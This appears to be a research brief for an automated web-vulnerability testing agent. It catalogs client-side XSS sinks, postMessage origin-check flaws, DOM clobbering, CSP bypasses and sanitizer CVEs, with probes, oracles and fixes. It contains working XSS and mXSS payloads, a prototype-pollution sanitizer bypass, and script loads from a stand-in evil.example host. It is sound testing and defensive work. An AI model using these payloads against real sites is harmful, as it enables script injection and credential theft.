# Client-Side Exploitation & Detection — Research Brief (2024-2026)

Target: Metis `metis/skills/vulnerabilities/recipes/*.yaml` `where` rows and `metis/skills/data/*` tables.
Every row below is shaped for one recipe row: **probe** = what goes in the request/DOM, **oracle** = what a
harness or HTTP response must show, **positive control** = proof the probe can detect the flaw at all,
**kill** = the specific defense that makes the probe fail, with the mechanism named.

## Evidence tiers used in this file

- **[VERIFIED-RUN]** — executed on 2026-11-27 in this workspace. Harness: Playwright 1.65.2, Chrome for
  Testing 159.0.8154.6 (`HeadlessChrome/159.0.8154.6`), Python 3.12, real HTTP responses with real CSP
  headers, real DOMPurify builds from npm. Scripts: `.zwork/research/probe_*.py`.
- **[VERIFIED-DOC]** — read at the cited URL on 2026-11-27 (advisory text, spec text, vendor doc). Quoted.
- **[UNVERIFIED]** — plausible, commonly repeated, but I did not confirm it in a browser or a primary
  source this run. Do not promote to a recipe `kill` without a run.

Version ground truth for this brief (OSV API queries executed 2026-11-27, `https://api.osv.dev/v1/query`):
DOMPurify latest **3.5.0** (2026-11-22); lodash latest **4.18.1**; sanitize-html **2.17.5**; bleach **6.4.0**;
jsoup **1.23.1**; Next.js 15.5.16 / 16.2.5; Handlebars 4.7.9.

---

## 0. Oracles that work in headless Chromium (read this before any payload)

`alert()` is auto-dismissed and returns nothing useful. Every XSS row in this brief uses one of these
**DOM-observable** oracles instead. All were run in the version above.

| Oracle | Exact expression | Observed | Notes |
|---|---|---|---|
| window flag | `String(window.__metis_xss)` | `"undefined"` → `"1"` | cheapest; pair with `Page.addScriptToEvaluateOnNewDocument` so it survives navigation **[VERIFIED-RUN]** |
| title | `document.title` | `"base"` → `"PWNED"` | survives same-document sinks; lost on navigation **[VERIFIED-RUN]** |
| attribute | `document.querySelector('#sink').dataset.pwned` | set by payload | use when the sink replaces the `document.title` element **[VERIFIED-RUN]** |
| node presence | `sink.querySelectorAll('[onerror],[onload],[onclick]').length` | `1` | proves the *markup* survived; must be paired with the flag to prove *execution* **[VERIFIED-RUN]** |
| CSP violation | `document.addEventListener('securitypolicyviolation', e => e.violatedDirective + ' ' + e.blockedURI)` | `script-src-elem https://evil.example/x.js` | the CSP-blocker oracle, see §2 **[VERIFIED-RUN]** |

Payload for the flag oracle (context-breaking already included):

```
<img src=x onerror="document.title='PWNED';window.__metis_xss=1">
<svg onload="document.title='PWNED';window.__metis_xss=1"></svg>
```

Both fired in headless Chromium 159 with a plain `innerHTML` sink **[VERIFIED-RUN]**. `document.title` is
set by the handler *before* the harness reads it, so no timing race if you poll ≥250 ms.

**A `<script>` inserted via `innerHTML` never executes** — measured: `flag:"undefined"`, `n:1` script node
present **[VERIFIED-RUN]**. This is the single most common false negative in automated XSS checks: the node
exists, the regex matches, nothing ran. Always assert the flag, never the node count alone.

---

## 1. XSS in 2026 — where it survives

### 1.1 Framework sinks (the sink is the framework's own escape hatch)

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 1.1.1 | React `dangerouslySetInnerHTML` | Server returns `{"html":"<img src=x onerror=window.__metis_xss=1>"}`; page does `dangerouslySetInnerHTML={{__html: data.html}}` | flag `1` + `[onerror]` node present | Same JSON rendered via `{data.html}` (children) → flag stays `undefined`, `<img>` appears as text | React escapes children automatically; only `dangerouslySetInnerHTML`/`innerHTML` refs bypass it. If the component passes the string through DOMPurify first, this row's kill is the sanitizer, not React | React docs `dangerouslySetInnerHTML`; Invicti 2025-05-01 https://www.invicti.com/blog/web-security/is-react-vulnerable-to-xss |
| 1.1.2 | Vue `v-html` | `{"html":"<img src=x onerror=window.__metis_xss=1>"}` rendered with `v-html="html"` | flag `1` | `{{ html }}` interpolation → encoded text, flag `undefined` | `v-html` sets `innerHTML` by design; `{{ }}` is the safe path. Vue docs: "never on user-provided content" | https://vuejs.org/api/built-in-directives.html#v-html (read 2026-11-27) |
| 1.1.3 | Angular `bypassSecurityTrustHtml` / `*TrustUrl` / `*TrustScript` / `*TrustStyle` / `*TrustResourceUrl` | Value flows into `[innerHTML]` after `sanitizer.bypassSecurityTrustHtml(v)`, or `[href]` after `bypassSecurityTrustUrl('javascript:window.__metis_xss=1')` | flag `1` on render (HTML) or on click (URL) | `[innerHTML]="html"` **without** bypass → Angular sanitizes: the docs' own example says it "removes the `script` element but keeps safe content such as the `<b>` element", flag `undefined`; `sanitize(v, SecurityContext.HTML)` also strips. *(strip behaviour is [VERIFIED-DOC], not run — I did not stand up an Angular app)* | `DomSanitizer.sanitize()` with the right `SecurityContext`; the five `bypassSecurityTrust*` calls are the only hole. Dev-mode console warning "sanitizing HTML stripped some content" is a **detection beacon** | https://angular.dev/best-practices/security (read 2026-11-27) |
| 1.1.4 | Svelte `{@html}` | `{@html content}` where `content` is the JSON field | flag `1` | `{content}` → escaped text | `{@html}` bypasses Svelte's escaping entirely; docs: "Never render unsanitized content" | https://svelte.dev/docs/svelte/@html (read 2026-11-27) |
| 1.1.5 | Next.js `beforeInteractive` script with untrusted input | App puts request-derived data into a `next/script` `strategy="beforeInteractive"` body | Serialized script content breaks the inline `<script>` boundary → arbitrary JS | Fixed build (≥15.5.16 / ≥16.2.5) HTML-escapes → no break-out | CVE-2026-44580, GHSA-gx5p-jg67-6x7h, published 2026-05-06; "serialized script content was not escaped safely before being embedded" | https://github.com/vercel/next.js/security/advisories/GHSA-gx5p-jg67-6x7h |
| 1.1.6 | Next.js App Router + CSP nonce | App Router page with a CSP nonce; probe the nonce-rendering path | CVE-2026-44581, "XSS in App Router applications using CSP nonces", affected 13.4.0–<15.5.16 and 16.0.0–<16.2.5 | Fixed build | Upgrade-only. Treat any Next 13.4+ App Router deploy with a nonce CSP as suspect until version-checked | GHSA-ffhc-5mcf-pf4q, published 2026-05-11, https://api.osv.dev/v1/vulns/GHSA-ffhc-5mcf-pf4q |

**Fingerprint before probing**: `__NEXT_DATA__`, `__NUXT__`, `ng-version`, `data-v-` attributes,
`svelte-` class hashes. Ship the bundle check with the row so the agent picks the right sink instead of
firing React payloads at Angular.

### 1.2 Sinks the static scanners still miss (2025–2026 additions)

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 1.2.1 | `Element.setHTMLUnsafe()` | `el.setHTMLUnsafe('<img src=x onerror=window.__metis_xss=1>')` | flag `1` — **measured: `flag2:"1"`** | `el.setHTML(same)` → flag `undefined` | `setHTML()` always strips XSS-unsafe content; `setHTMLUnsafe` does not unless given `{sanitizer:"default"}`. Also: "declarative shadow roots in the input will be parsed into the DOM" — a `setHTML`-hardened app can still be reached via DSD | MDN https://developer.mozilla.org/en-US/docs/Web/API/Element/setHTMLUnsafe (modified 2026-03-13); MDN Trusted Types sink list, read 2026-11-27 **[VERIFIED-RUN]** |
| 1.2.2 | `Document.parseHTMLUnsafe()` | `document.parseHTMLUnsafe('<img src=x onerror=…>')` then append the fragment | flag `1` | `parseHTML()` / sanitizer variant | Same split as 1.2.1; also a TrustedHTML sink | MDN Trusted Types "TrustedHTML" list, read 2026-11-27 |
| 1.2.3 | `iframe srcdoc` | `<iframe srcdoc="<script>parent.document.title='SRC'</script>"></iframe>` into an `innerHTML` sink | `document.title` becomes `"SRC"` — **measured** | `srcdoc` fed through DOMPurify 3.5.0 → no title change | DOMPurify strips `srcdoc`; a permissive allow-list that keeps `srcdoc` re-opens it. Note CSP inheritance: `srcdoc` inherits the parent policy, so a nonce-less parent blocks it | **[VERIFIED-RUN]** |
| 1.2.4 | `Range.createContextualFragment()` / `insertAdjacentHTML` | Same payload through either API | flag `1` | `textContent` / `insertAdjacentText` | Both are parser sinks. `insertAdjacentHTML('beforeend', …)` behaves like `innerHTML`, including "script does not run, handlers do" | MDN Trusted Types sink list; **[VERIFIED-RUN]** for the handler half via `innerHTML` |
| 1.2.5 | Client-side path traversal into a sink (CSPT2XSS) | `fetch('/api/items/' + id)` with `id = ../../v1/upload/<uuid>/meta.json` where that JSON has an attacker-controlled field the UI assigns to `innerHTML` | The traversal request returns **200 with a same-origin body** (not 404) and the field reaches the sink → flag `1` | Sibling id without `../` → 200 but benign body, flag `undefined`; `%2e%2e%2f` variant for normalizing proxies | Server rejects dot segments, or client normalizes with `new URL(id, base)` and rejects `..`; or the fetched field is consumed as text/JSON scalar, never as HTML | Doyensec CSPT2CSRF, 2024-07-02 https://blog.doyensec.com/2024/07/02/cspt2csrf.html (sources: URL fragment, query, path params, DB data) |
| 1.2.6 | Client-side template injection (CSTI) in an SPA | Angular: `{{constructor.constructor('window.__metis_xss=1')()}}`. Vue 2 with a runtime compiler: the same expression through a `compile()` path | flag `1` | Same string into `textContent` → printed literally, flag `undefined`; `{{ }}` injected through `v-html` on Vue 3 runtime-only build → inert | Angular AOT + no runtime template compilation; Vue 3 runtime-only build (`vue.runtime.esm-bundler.js`) has no compiler, so `{{ }}` in injected HTML is inert | Angular security guide (AOT, "never create templates by concatenating user input"); **[VERIFIED-RUN]** for the "injected `{{ }}` through `v-html` is inert" half |

> CSTI positioning: in 2026 CSTI is *rare* in Vue 3/React apps because the runtime compiler is stripped.
> It survives in (a) AngularJS 1.x loaded on the page (see §2 JSONP/Angular gadget), (b) Vue 2 full builds,
> (c) server-side template engines echoed into client templates. Do not spend budget on CSTI before the
> framework version proves a compiler is present.

### 1.3 postMessage handlers with broken origin checks

Measured against synthetic `origin` strings in Chromium 159 **[VERIFIED-RUN]**. The table below is the
*result* of that run: which attacker-controlled origin strings pass each check.

| Check written by the app | Attacker origin that passes | Why | Kill |
|---|---|---|---|
| `e.origin.indexOf('trusted.example') !== -1` | `https://trusted.example.attacker.example`, `https://attacker.example/trusted.example`, `https://attacker.example/?x=trusted.example`, `https://trusted.example@attacker.example`, `https://attacker.example#https://trusted.example`, `https://evil-trusted.example`, **`https://nottrusted.example`** | substring anywhere in the string | `e.origin !== 'https://trusted.example'` exact compare |
| `e.origin.endsWith('trusted.example')` | `https://attacker.example/trusted.example`, `https://evil-trusted.example`, **`https://nottrusted.example`** | no label boundary | exact compare, or `new URL(e.origin).hostname === 'trusted.example'` |
| `e.origin.includes('trusted.example')` | all of the above | same as indexOf | exact compare |
| `e.origin.startsWith('https://trusted.example')` | `https://trusted.example.attacker.example`, `https://trusted.example@attacker.example` | prefix, not origin | exact compare |
| `/^https:\/\/trusted\.example/` (unescaped `.`) | `https://trusted.example.attacker.example`, `https://trusted.example@attacker.example` | `.` matches any char; no `$` anchor | `/^https:\/\/trusted\.example$/` |
| `o === 'https://trusted.example' \|\| o === 'null'` | `"null"` | null origin accepted | drop the null case; see below |

**The `null` origin is real and reachable.** Measured `origin === "null"` from both a `sandbox="allow-scripts"`
iframe and a `data:text/html` iframe **[VERIFIED-RUN]**. That is the delivery vehicle for the `null`-accepting
handler: an attacker page embeds the victim as a frame, or navigates a popup to a `data:` URL, and posts with
`targetOrigin:'*'`. `sandbox` without `allow-same-origin` is the cheapest way to obtain it.

Handler-side oracle (works even when the sink is a store, not HTML):

```js
// injected before app boot
window.__metis_pm = [];
addEventListener('message', e => window.__metis_pm.push([e.origin, typeof e.data, Object.keys(e.data||{}).slice(0,5)]), true);
```

Then post a canary object and read `window.__metis_pm`: it proves the listener is reachable and *which*
fields it touches, before you spend a payload on a sink.

| # | Technique | Exact probe | Oracle | Positive control | Kill | Source + date |
|---|---|---|---|---|---|---|
| 1.3.1 | `postMessage` → `innerHTML` | From attacker origin `https://evil.example`: `frames[0].postMessage({html:'<img src=x onerror=window.__metis_xss=1>'},'*')`; handler does `el.innerHTML = e.data.html` after a broken origin check | flag `1` inside the framed victim (read via CDP `Runtime.evaluate` in that frame) | Same message with `e.origin` exact-checked → flag stays `undefined`; and a benign `{html:'hi'}` → DOM text changes, proving delivery | Exact-origin compare + never assign message data to an HTML sink | RFC 9700 §4.17.1.1 / §4.17.2 (Jan 2025): "Clients MUST utilize exact string matching to compare the initiator origin" https://www.rfc-editor.org/rfc/rfc9700.html |
| 1.3.2 | `postMessage` with `targetOrigin:'*'` leaking a token | Open the app in a popup from `evil.example`; app posts `{token}` with `'*'` | `window.addEventListener('message', …)` on the attacker page receives the token | App posting with `targetOrigin:'https://app.example'` → nothing arrives at `evil.example` | Exact `targetOrigin`; MDN: "Always specify an exact target origin, not `*`" | MDN https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage (read 2026-11-27); RFC 9700 §4.17.2 |
| 1.3.3 | `BroadcastChannel` | Same-origin only — not cross-origin reachable. Only useful *after* an XSS on the origin, to reach other tabs | channel message observed in a second tab of the same origin | — | N/A cross-origin. Do not file a BroadcastChannel finding without a same-origin foothold | MDN postMessage "See also: BroadcastChannel — For same-origin communication" |

### 1.4 DOM clobbering gadgets

Measured in Chromium 159 **[VERIFIED-RUN]**:

| Gadget | Injected markup | What actually happens | Detection probe |
|---|---|---|---|
| `form.attributes` / `form.action` | `<form id=f1 onclick=…><input name=attributes><input name=action></form>` | `f.attributes` → `[object HTMLInputElement]`, `.length` → `undefined`; `f.action` → `[object HTMLInputElement]` | `Object.prototype.toString.call(form.attributes) !== '[object NamedNodeMap]'` |
| `document.forms` | `<img name="forms">` | `document.forms` → `[object HTMLImageElement]` | `document.forms instanceof HTMLCollection` is `false` |
| `document.currentScript` | `<img name="currentScript" src="https://attacker.example/x.js">` | `document.currentScript.tagName === 'IMG'` — **the clobber works** | during a bundler's runtime: `document.currentScript.tagName !== 'SCRIPT'` |
| `window.location` | `<a id="location" href="https://evil.example/">` | **does not clobber** — `typeof window.location` stays `object`, value `about:blank` | `window.location` is `[LegacyUnforgeable]`; skip this gadget |
| `<base href>` | `<base href="https://evil.example/">` | Rewrites resolution of every relative script/URL on the page | requires `base-uri` absent from CSP — see §2 |

| # | Technique | Exact probe | Oracle | Positive control | Kill | Source + date |
|---|---|---|---|---|---|---|
| 1.4.1 | Bundler `document.currentScript` clobber → remote chunk load | Inject `<img name="currentScript" src="https://attacker.example/">` into any scriptless-HTML sink, on a page bundling Vite/Rollup/webpack with `import.meta.url` or `publicPath:'auto'` | Network: a request to `https://attacker.example/<chunk>.js` right after the bundle runs; then flag `1` if that host serves JS | Same page with the `<img>` name changed to `currentScriptX` → no request to attacker host | Bundler fixed: webpack ≥5.94.0; Vite 5.4.6 / 5.3.6 / 5.2.14 / 5.1.8 / 4.5.4 / 3.2.11; Rollup 4.22.4 / 3.29.5 / 2.79.2 — all add `tagName === 'SCRIPT'` before trusting `.src` | CVE-2024-43788 GHSA-4vvj-4cpr-p986 (2024-08-27); CVE-2024-45812 GHSA-64vr-g452-qvp3 (2024-09-17); CVE-2024-47068 GHSA-gcx4-mw62-g8wm (2024-09-21) |
| 1.4.2 | `form.attributes` clobber → bypass a client-side attribute filter | `<form onclick=window.__metis_xss=1><input id=attributes>Click` | flag `1` when clicked, while the page's own filter reported "0 attributes removed" | Same payload with `<input id=attributes>` removed → the filter strips `onclick`, flag `undefined` | Filter must assert `element.attributes instanceof NamedNodeMap` before iterating; OWASP DOM Clobbering Prevention | PortSwigger DOM clobbering https://portswigger.net/web-security/dom-based/dom-clobbering (read 2026-11-27) **[VERIFIED-RUN]** for the clobber itself |
| 1.4.3 | Named-form clobber feeding a dynamic `import()` / `script.src` | `<a id=someObject><a id=someObject name=url href=//evil.example/evil.js>` against `let o = window.someObject \|\| {}; s.src = o.url` | Request to `//evil.example/evil.js` | Change the second anchor's `name` → no request | Same as 1.4.2: type-check before use; avoid `window.x \|\| {}` | PortSwigger DOM clobbering, same URL |

Two named-asset gadgets that are commonly listed as "clobberable" but are **not**, so do not ship them:
`window.location` (`[LegacyUnforgeable]`) and `document.cookie`.
Source for the unforgeable list: HTML Standard §7.2.2 IDL block (`[LegacyUnforgeable] readonly attribute
Location location`) https://html.spec.whatwg.org/multipage/nav-history-apis.html#the-window-object.

---

## 2. CSP — current bypass families, and proving CSP is the blocker

### 2.1 Measured CSP behaviour (real headers, Chromium 159)

| Policy | Body | Result |
|---|---|---|
| *(none)* | `<script>window.__X='inline'</script>` | `flag:"inline"` |
| `script-src 'nonce-AAA'` | inline, no nonce | blocked, `flag:"undefined"` |
| `script-src 'nonce-AAA' 'unsafe-inline'` | inline, no nonce | **blocked** — a nonce makes `'unsafe-inline'` inert |
| `script-src 'unsafe-inline'` | inline | `flag:"inline"` |
| `script-src 'nonce-AAA' 'strict-dynamic' https:` | `<script src="https://evil.example/x.js">` (parser-inserted) | blocked, no request |
| `script-src 'nonce-AAA' 'strict-dynamic' https:` | nonce'd script does `document.createElement('script').src='https://evil.example/x.js'` | **`flag:"EXTERNAL"`, request to evil.example** — strict-dynamic is a *gadget amplifier* |
| `script-src 'self' https:` , no `base-uri` | `<base href="https://evil.example/"><script src="app.js">` | **`flag:"EXTERNAL"`, request to `https://evil.example/app.js`** |
| `script-src 'self' https:; base-uri 'none'` | same | blocked, no request |
| `script-src 'self' 'unsafe-inline' https://evil.example` + `<script type=importmap>` remapping `"m"` → evil | `import 'm'` | **`flag:"EXTERNAL"`** |
| `script-src 'self' 'unsafe-inline'` (evil not allowed) | same importmap | blocked, no request |

All rows **[VERIFIED-RUN]**, `probe_csp.py` / `probe_csp2.py` / `probe_csp3.py`.

### 2.2 Rows

| # | Technique | Exact probe | Oracle | Positive control | Kill | Source + date |
|---|---|---|---|---|---|---|
| 2.2.1 | `'unsafe-inline'` present with a nonce | Inject `<script>window.__metis_xss=1</script>` | flag stays `undefined` → the nonce wins, **not** a finding | Remove the nonce from the policy (lab copy) → flag `1` | Nonce (or hash) present; per CSP3 §6.7.3.2 a nonce source makes `allow all inline` false | CSP3 WD 2026-05-05 §6.7.3.2 https://www.w3.org/TR/CSP3/ **[VERIFIED-RUN]** |
| 2.2.2 | `'strict-dynamic'` + a gadget | Nonce'd/whitelisted script that creates a `script` element from attacker-influenced data (`document.createElement('script'); s.src = userControlled`) | Request to attacker host + flag `1` | Same injection on a policy without `strict-dynamic` → parser-inserted `<script src>` blocked | Remove `strict-dynamic`; or fix the gadget (the framework's dynamic loader) | CSP3 §8.2 note: "With 'strict-dynamic', scripts created at runtime will be allowed to execute. If the location of such a script can be controlled by an attacker, the policy will then allow the loading of arbitrary scripts." **[VERIFIED-RUN]** |
| 2.2.3 | `base-uri` missing → `<base>` hijack | Inject `<base href="https://evil.example/">` + force a relative script load | Request to `https://evil.example/app.js` when `script-src` allows `https:` or `*` | `base-uri 'none'` / `'self'` → no request | Add `base-uri 'none'`. Note: **`base-uri` does not fall back to `default-src`** | CSP3 §6.3.1; **[VERIFIED-RUN]** |
| 2.2.4 | `importmap` re-points a bare specifier | `<script type="importmap">{"imports":{"m":"https://evil.example/m.js"}}</script><script type="module">import 'm'</script>` | Module fetched from evil.example, flag `1` | Same map with the host not in `script-src` → blocked | `script-src` must not allow the mapped host; import maps bypass host allow-lists only where the host is already allowed | MDN `<script type="importmap">` (modified 2026-11-05); **[VERIFIED-RUN]** |
| 2.2.5 | JSONP endpoint inside `script-src` | `GET https://allowed.example/jsonp?callback=window.__metis_xss%3D1//` | Response is `window.__metis_xss=1//({"…"})` and executes as a script from the allowed origin | Same URL with `callback=alert` → the app rejects/sanitises the callback name (proves the endpoint validates) | Remove the host from `script-src`, or the endpoint must whitelist callback names | PortSwigger "Blind trust: stealing credentials through CSP", 2026-11-11, describes the family and a 350-gadget dataset (cspbypass.com) https://portswigger.net/research/blind-trust-stealing-credentials-through-csp |
| 2.2.6 | CSP reporting endpoint leaks the URL | Read the `report-uri` / `report-to` target; trigger a violation on a URL carrying a token | The report body's `document-uri` / `blocked-uri` contains the full page URL — CSP3 §5.4 strips **only the fragment** | Violation on a URL without secrets → report carries only the path | Treat report endpoints as untrusted; strip the query before reporting | CSP3 §5.4 "Strip URL for use in reports" https://www.w3.org/TR/CSP3/#strip-url-for-use-in-reports |
| 2.2.7 | `form-action` omitted → credential theft with zero JS | Reflected HTML sink: `<form><input name=u><input type=password name=p><textarea name=inj>…</textarea><input type=submit></form>`; `default-src 'none'; form-action 'self'` | Victim submits → credentials land in the query string of the same origin, then a `<meta http-equiv=refresh>` forwards them out | Add `form-action 'none'` → submission blocked | `form-action` has **no fallback to `default-src`**; set it explicitly | PortSwigger 2024-03-05 https://portswigger.net/research/using-form-hijacking-to-bypass-csp and 2026-11-11 (same family, `default-src 'none'` + `form-action 'self'`) |
| 2.2.8 | Trusted Types default policy is a pass-through | With `require-trusted-types-for 'script'`, find `trustedTypes.createPolicy('default', …)`; if it returns the input unmodified, inject `<img src=x onerror=…>` into any `innerHTML` sink | flag `1` — the default policy laundered it | A build without `require-trusted-types-for` → same payload also runs (proves the sink); a strict policy → `TypeError` in console | The default policy must sanitize; `trusted-types` directive must not allow the `default` name | MDN Trusted Types API (modified 2026-05-14): default policy is for "transitioning from legacy code" **[VERIFIED-RUN]** for `trustedTypes` presence; the pass-through behaviour is per-spec, not run here |
| 2.2.9 | Trusted Types bypass via a non-direct sink | `document.createTextNode(payload)` → `script.appendChild(node)` → `body.appendChild(script)` | Script executes even with TT enforced, because checks run at *insertion* | — | TT is not a complete sink model: MDN lists "indirect injection sinks" explicitly | MDN Trusted Types API, "Indirect injection sinks" section, read 2026-11-27 |
| 2.2.10 | Weak nonce (reused / predictable) | Two requests; compare `nonce-` values | Identical nonce across responses → replayable | Fresh nonce per response | Per-response random nonce; Angular docs: "Always ensure that the nonces you provide are unique per request" | https://angular.dev/best-practices/security |

### 2.3 Proving CSP is the blocker (never call the finding false)

The rule that replaces "CSP blocked it, so it's not a bug":

1. **Classify the reflection first.** If the payload is reflected unencoded at all, the injection is real.
   CSP is a mitigation, not an absence of vulnerability. Record it as `xss` with `csp_blocked: true`.
2. **Name the directive that blocked it.** Read `securitypolicyviolation`: `e.violatedDirective`,
   `e.blockedURI`, `e.sourceFile`, `e.lineNumber` **[VERIFIED-RUN]**. `script-src-elem` vs
   `script-src-attr` tells you whether an inline `<script>` or an `on*` handler was refused — two different
   fixes and two different bypass families.
3. **Run the header-only control.** Re-fetch the same URL with the CSP header removed (proxy rewrite, or a
   lab copy). If the flag flips to `1`, you have proven the payload is live and CSP is the only blocker.
   This is the positive control for every CSP row.
4. **Then try the bypass families in order**: (a) `'unsafe-inline'` + nonce? dead. (b) any allowed host
   that serves JSONP/AngularJS? (c) `base-uri` missing? (d) `strict-dynamic` + a runtime script-creation
   gadget? (e) `form-action` missing → credential theft without JS? (f) Trusted Types default policy?
5. If none apply, file the injection as a real finding with `impact: requires_csp_bypass` and the
   violation event as evidence. **Do not downgrade to informational.**

---

## 3. Sanitizer bypasses current in 2024–2026

### 3.1 DOMPurify — the version table that matters

I installed and ran two builds against the same payload set **[VERIFIED-RUN]**:

| Version | `CUSTOM_ELEMENT_HANDLING` PP (CVE-2026-41238) | Result |
|---|---|---|
| 3.2.3 | `Object.prototype.tagNameCheck=/.*/; Object.prototype.attributeNameCheck=/.*/;` then `sanitize('<x-x onfocus=window.__P=1 tabindex=0 autofocus>')` | **BYPASS**: output `<x-x autofocus="" tabindex="0" onfocus="window.__P=1"></x-x>`, 1 handler |
| 3.2.4 | same | clean (empty string), 0 handlers |

Advisory text confirms the mechanism: `CUSTOM_ELEMENT_HANDLING = cfg.CUSTOM_ELEMENT_HANDLING || {}` resolves
`tagNameCheck`/`attributeNameCheck` through `Object.prototype`; affected **3.0.1–3.3.3**. Severity CVSS 7.1,
published 2026-04-20.
https://github.com/cure53/DOMPurify/security/advisories/GHSA-v9jr-rg53-9pgp

Current advisory set (from the repo's advisory list + OSV, read 2026-11-27). **All fixed by 3.5.0 / 3.4.18**:

| CVE / GHSA | Class | Affected | Fixed | Date |
|---|---|---|---|---|
| CVE-2024-45801 / GHSA-mmhx-hmjr-r674 | nesting mXSS + PP weakening `__depth` | <2.5.4, <3.1.3 | 2.5.4 / 3.1.3 | 2024-09-16 |
| CVE-2024-47875 / GHSA-gx9m-whjm-85jf | nesting-based mXSS | <2.5.0, 3.0.0–<3.1.3 | 2.5.0 / 3.1.3 | 2024-10-11 |
| CVE-2024-48910 / GHSA-p3vf-v8qc-cwcr | prototype pollution | — | — | 2024-10-31 |
| CVE-2025-26791 / GHSA-vhxf-7vqr-mrjg | template-literal / `SAFE_FOR_TEMPLATES` | <3.2.4 | 3.2.4 | 2025-02-14 |
| CVE-2025-15599 / GHSA-v8jm-5vwx-cfxm | attribute sanitization bypass | 3.1.3–<3.2.7, 2.5.3–2.5.8 | 3.2.7 | 2026-03-03 |
| CVE-2026-0540 / GHSA-v2wj-7wpq-c8vv | rawtext `SAFE_FOR_XML` gap | 3.1.3–<3.3.2, 2.5.3–<2.5.9 | 3.3.2 / 2.5.9 | 2026-03-03 |
| CVE-2026-3126 / GHSA-h8r8-wccr-v5f2 | mXSS via re-contextualization (`xmp`/`script`/`iframe`/`noembed`/`noframes`/`noscript` wrappers) | 3.3.1 | 3.3.2 | 2026-03-25 |
| CVE-2026-41238 / GHSA-v9jr-rg53-9pgp | PP → `CUSTOM_ELEMENT_HANDLING` | 3.0.1–3.3.3 | 3.3.4 | 2026-04-20 |
| CVE-2026-47423 / GHSA-87xg-pxx2-7hvx | `<selectedcontent>` re-clone | 3.4.4 | 3.4.5 | 2026-06-01 |
| CVE-2026-65913 / GHSA-cj63-jhhr-wcxv | `USE_PROFILES` Array.prototype PP | <3.3.2 | 3.3.2 | 2026-04-03 |
| CVE-2026-66010 / GHSA-c2j3-45gr-mqc4 | `CUSTOM_ELEMENT_HANDLING` skips `afterSanitizeElements` | — | 3.4.12 | 2026-07-11 |
| CVE-2026-75838 / GHSA-55q2-fjhq-7xh7 | `IN_PLACE` hook removal leaves a detached subtree armed | — | 3.5.0 | 2026-08-03 |
| CVE-2026-49978 / GHSA-rp9w-3fw7-7cwq | `IN_PLACE` + attached shadow root inside `<template>.content` | — | 3.4.15-class | 2026-05-27 |

**Exploitability rule for the agent:** the *string* API (`DOMPurify.sanitize(html)`) followed by
`el.innerHTML = clean` is the well-tested path. All `IN_PLACE`, hook-customized, `RETURN_DOM`, and
`CUSTOM_ELEMENT_HANDLING` configurations are where 2026's CVEs live — version-check those first, and if the
target uses hooks at all, your window is far wider.

**Test vector set that produced bypasses historically** — all clean on 3.2.4 and 3.5.0 here
**[VERIFIED-RUN]**; use it as the *positive control set* on an older build:

```
<svg></p><style><a id="</style><img src=x onerror=window.__P=1>"></svg>
<noscript><p title="</noscript><img src=x onerror=window.__P=1>">
<textarea><p title="</textarea><img src=x onerror=window.__P=1>">
<img src=x alt="</xmp><img src=x onerror=window.__P=1>">   (wrapped in <xmp> after sanitize → CVE-2026-3126)
<math><mtext><table><mglyph><style><img src=x onerror=window.__P=1>
<svg><p><style><img src=x onerror=window.__P=1></style></p></svg>
<svg><foreignObject><xmp><img src=x onerror=window.__P=1></xmp></foreignObject></svg>
```

If your harness cannot make one of these fire on a known-vulnerable version, the harness is broken — not
the target. That is exactly what a positive control is for.

The authoritative statement of scope, from the maintainers (wiki, edited 2026-09-09): "As of DOMPurify
3.4.15, every attack class catalogued on this page has a corresponding defense … A clean jsdom result is
necessary but not sufficient. The authoritative confirmation for the parser-dependent classes is the
project's Playwright matrix across Chromium, Firefox, and WebKit."
https://github.com/cure53/DOMPurify/wiki/Attack-Classes-&-Bypass-History

### 3.2 sanitize-html (Node)

| CVE / GHSA | Class | Affected | Fixed | Date |
|---|---|---|---|---|
| CVE-2026-40186 / GHSA-9mrh-v2v3-xpfm | `allowedTags` bypass: entity-decoded text inside `nonTextTags` (`textarea`, `option`) | 2.17.2 | 2.17.3 | 2026-04-16 |
| CVE-2026-44990 / GHSA-rpr9-rxv7-x643 | `xmp` raw-text passthrough | 2.17.3 | 2.17.4 | 2026-05-14 |
| CVE-2026-53606 / GHSA-vccv-cmxp-4j9h | URI scheme check only applied to `href/src/cite` → `javascript:` survives in `action`, `formaction`, `data`, `poster`, `background` | 1.18.0–<2.17.5 | 2.17.5 | 2026-07-31 |
| CVE-2026-63670 / GHSA-jxwj-j7wr-gfrw | mXSS via literal `</textarea/>` solidus close | — | — | 2026 |
| CVE-2026-84371 / GHSA-g8qq-57p8-ggw5 | SVG SMIL URI-list scheme-policy bypass | — | — | 2026 |

Probe for CVE-2026-53606: allow `formaction` in config, feed
`<button formaction="javascript:window.__metis_xss=1">x</button>`; click. Oracle: flag `1`. Positive control:
`<a href="javascript:…">` is stripped by the same build (proves the sanitizer runs and only the attribute
gate is missing).

### 3.3 bleach / nh3 / bluemonday / Jsoup

| Library | Current hole | Fixed | Source |
|---|---|---|---|
| bleach (PyPI) | URI sanitization lets disallowed schemes through when the scheme contains a code point > U+00A0; `formaction` not scheme-checked at all | **6.4.0** (both advisories, 2026-06-16) | GHSA-8rfp-98v4-mmr6, GHSA-gj48-438w-jh9v |
| nh3 (PyPI) | No advisories in OSV as of 2026-11-27 (it wraps Ammonia/Rust) | n/a | OSV query returned zero entries — **report as "no known advisories", not "safe"** |
| jsoup (Maven) | `Cleaner` can emit active markup when a custom `Safelist` allows raw-text elements whose name ends in a control character | **1.23.1** (CVE-2026-71497, 2026-08-06) | GHSA-pmhh-3w7g-xqp8 |
| jsoup | `Safelist.preserveRelativeLinks(true)` defeats scheme checks | 1.15.3-class (CVE-2022-36033) | GHSA-gp7f-rwcx-9369 |
| sanitize-html historical | whitelisting `math`/`svg` + a raw tag (`noscript`) → mXSS | bleach ≥3.1.4 equivalent | CVE-2020-6802, CVE-2020-6816 |

**bluemonday**: I found no 2024–2026 CVE in OSV for `github.com/microcosm-cc/bluemonday`. Its documented
policy contract is UGCPolicy vs StrictPolicy; the recurring foot-gun is `AllowStyling()` /
`AllowAttrs("style")` re-introducing CSS injection, and `AllowUnsafe(true)` which disables the sanitizer
entirely. **[UNVERIFIED]** for any 2025–2026 bypass — do not ship a bluemonday bypass row without a run.

### 3.4 The server-vs-browser parser differential method (this is the mXSS engine)
